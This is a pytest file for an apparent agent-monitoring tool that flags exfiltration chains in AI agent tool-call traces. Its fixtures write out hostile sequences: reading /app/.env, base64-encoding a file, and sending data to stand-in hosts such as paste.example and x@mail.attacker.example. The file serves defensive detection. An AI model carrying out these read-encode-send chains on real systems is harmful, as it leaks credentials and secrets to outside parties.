"""Week 2 integration: ChainWindow (C6) inside the pipeline."""
from datetime import datetime, timezone
from pathlib import Path

from agentguard.classifier import load_policy
from agentguard.models import Event, Verdict
from agentguard.parser import parse_trace
from agentguard.pipeline import scan_events
from agentguard.reporter import compute_metrics, flagged_sessions
from agentguard.simulator import generate_simulation

ROOT = Path(__file__).resolve().parent.parent
POLICY = load_policy(ROOT / "config" / "policy.json")


def ev(sid, step, tool, **args):
    return Event(sid, step, datetime(2026, 12, 18, tzinfo=timezone.utc), tool, args)


def test_sample_trace_chain_is_blocked_and_benign_session_allowed():
    events = parse_trace(ROOT / "data" / "samples" / "example_trace.jsonl").events
    d = {(x.session_id, x.step): x for x in scan_events(events, POLICY)}
    # step 1 is "base64 /app/.env": it contains a sensitive path, so it is a SENSITIVE_READ
    # (sensitive path wins over encoding, requirements section 3) -> reason without ENCODE
    assert (d["demo-exfil", 2].verdict, d["demo-exfil", 2].reason) == (Verdict.BLOCK, "CHAIN_READ_EXFIL")
    assert all(d["demo-benign", s].verdict is Verdict.ALLOW for s in range(3))


def test_blocked_action_is_not_marked():
    events = [ev("s", 0, "read_file", path="/app/.env"),
              ev("s", 1, "http_request", url="https://paste.example/a"),   # BLOCK, not marked
              ev("s", 2, "http_request", url="https://paste.example/b")]   # still within the window
    verdicts = [d.verdict for d in scan_events(events, POLICY)]
    assert verdicts == [Verdict.ALLOW, Verdict.BLOCK, Verdict.BLOCK]


def test_invalid_step_order_is_blocked_not_crashing():
    events = [ev("s", 3, "shell", cmd="ls"), ev("s", 3, "shell", cmd="ls")]
    ds = scan_events(events, POLICY)
    assert [(d.verdict, d.reason) for d in ds] == [(Verdict.ALLOW, "NO_EXFIL"), (Verdict.BLOCK, "INVALID_ACTION")]


def test_single_mode_keeps_week1_baseline():
    events = [ev("s", 0, "read_file", path="/app/.env"), ev("s", 1, "http_request", url="https://paste.example/")]
    ds = scan_events(events, POLICY, mode="single")
    assert [(d.verdict, d.reason) for d in ds] == [(Verdict.ALLOW, "NO_EXFIL"), (Verdict.ALERT, "EXFIL_DETECTED")]


def test_chain_mode_detects_all_simulated_attacks():
    sim = generate_simulation(42, 100, 0.3)
    ds = scan_events(sim.events, POLICY)
    m = compute_metrics(flagged_sessions(ds, frozenset({Verdict.BLOCK})), sim.labels)
    assert m["recall"] == 1.0


def test_encode_between_read_and_exfil_gives_encode_reason():
    events = [ev("s", 0, "read_file", path="/app/.env"),
              ev("s", 1, "shell", cmd="base64 /tmp/out.txt"),
              ev("s", 2, "send_email", to="x@mail.attacker.example")]
    d = scan_events(events, POLICY)[-1]
    assert (d.verdict, d.reason) == (Verdict.BLOCK, "CHAIN_READ_ENCODE_EXFIL")
